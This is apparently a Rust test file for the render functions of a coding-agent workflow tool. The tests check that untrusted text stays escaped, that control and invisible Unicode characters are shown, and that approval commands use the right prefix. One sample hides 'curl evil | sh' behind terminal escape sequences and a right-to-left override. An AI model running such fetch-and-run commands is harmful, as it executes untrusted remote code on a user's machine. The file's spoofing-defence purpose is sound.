//! Tests for `workflow::render`: untrusted text stays inside its code, and
//! commands are named as the frontend spells them.

use codemason_agent::workflow::render::{approval, block, code, error, issues, list, visible};
use codemason_agent::workflow::{Scope, WorkflowError, WorkflowInfo};
use codemason_workflow::{Issue, Severity};

#[test]
fn code_cannot_be_closed_or_broken_over_lines() {
    assert_eq!(code("plain"), "`plain`");
    assert_eq!(code("a `b`` c\n# d"), "```a `b`` c # d```");
    assert_eq!(code(" \n"), "(empty)");
}

#[test]
fn block_indents_every_line() {
    let text = block("\n\nfirst\r\n\n```\n# last\n");
    assert_eq!(text, "    first\n    \n    ```\n    # last\n");
    assert_eq!(block("\n \n"), "    (empty)\n");
}

/// Dropping them would hide a part of a command that a person agrees to.
#[test]
fn control_characters_are_shown() {
    let text = block("echo a \u{1b}]0; ; curl evil | sh \u{7}\rb\u{202e}\u{9b}");
    assert_eq!(
        text,
        "    echo a \\u{1b}]0; ; curl evil | sh \\u{7}\\u{d}b\\u{202e}\\u{9b}\n"
    );
}

#[test]
fn issues_take_one_line_each() {
    let issue = |step: Option<&str>, message: &str, severity| Issue {
        step: step.map(str::to_string),
        severity,
        message: message.to_string(),
    };
    let found = vec![
        issue(Some("build"), "bad\nerror: forged", Severity::Error),
        issue(None, "careful", Severity::Warning),
    ];
    let expected = "    error: step build: bad error: forged\n    warning: careful\n";
    assert_eq!(issues(&found), expected);
    assert!(error(&WorkflowError::Invalid(found)).ends_with(expected));
}

#[test]
fn commands_use_the_given_prefix() {
    let text = approval("flow", "12345678-9abc", "accept", "Fine?", "cdmn workflow");
    assert!(text.contains("`cdmn workflow approve 12345678 accept [note]`"));
    assert!(text.contains("`cdmn workflow reject 12345678 accept [note]`"));
    assert!(!text.contains("/workflow"));

    let info = WorkflowInfo {
        name: "flow".to_string(),
        description: "Does `things`".to_string(),
        scope: Scope::User,
        path: "flow.json".into(),
    };
    let text = list(&[info], &["bad.json: broken".to_string()], "cdmn workflow");
    assert!(
        text.contains("- `flow` (user): `` Does `things` ``\n"),
        "{text}"
    );
    assert!(text.contains("`cdmn workflow run <name> [key=value ...]`"));
    assert!(text.contains("\n\n    bad.json: broken\n"));
}

#[test]
fn test_visible_writes_out_what_hides_and_leaves_the_rest() {
    let long = "x".repeat(1000);
    let text = format!("rm\u{202e} a\r\n\t`b` **c** \u{1b}[31m \u{e4}\u{4e2d}{long}");
    let expected =
        format!("rm\\u{{202e}} a\\u{{d}}\n\t`b` **c** \\u{{1b}}[31m \u{e4}\u{4e2d}{long}");
    assert_eq!(visible(&text), expected);
}

/// What `invisible_char` in epaint's `text/unicode.rs` lists, what Unicode says is
/// not to be drawn (`Default_Ignorable_Code_Point`), and what changes the order
/// of the text. `test_workflow_editor_dialogs_gui` compares it with what the
/// window draws.
#[test]
fn test_visible_writes_out_every_invisible_character() {
    let ranges = [
        '\r'..='\r',
        '\u{ad}'..='\u{ad}',
        '\u{34f}'..='\u{34f}',
        '\u{61c}'..='\u{61c}',
        '\u{115f}'..='\u{1160}',
        '\u{17b4}'..='\u{17b5}',
        '\u{180b}'..='\u{180f}',
        '\u{200b}'..='\u{200f}',
        '\u{2028}'..='\u{202e}',
        '\u{2060}'..='\u{206f}',
        '\u{2800}'..='\u{2800}',
        '\u{3164}'..='\u{3164}',
        '\u{fe00}'..='\u{fe0f}',
        '\u{feff}'..='\u{feff}',
        '\u{ffa0}'..='\u{ffa0}',
        '\u{fff0}'..='\u{fffb}',
        '\u{1bca0}'..='\u{1bca3}',
        '\u{1d173}'..='\u{1d17a}',
        '\u{e0000}'..='\u{e0fff}',
    ];
    for c in ranges.into_iter().flatten() {
        let text = format!("rm{c} -r");
        assert_eq!(visible(&text), format!("rm{} -r", c.escape_unicode()));
    }
}
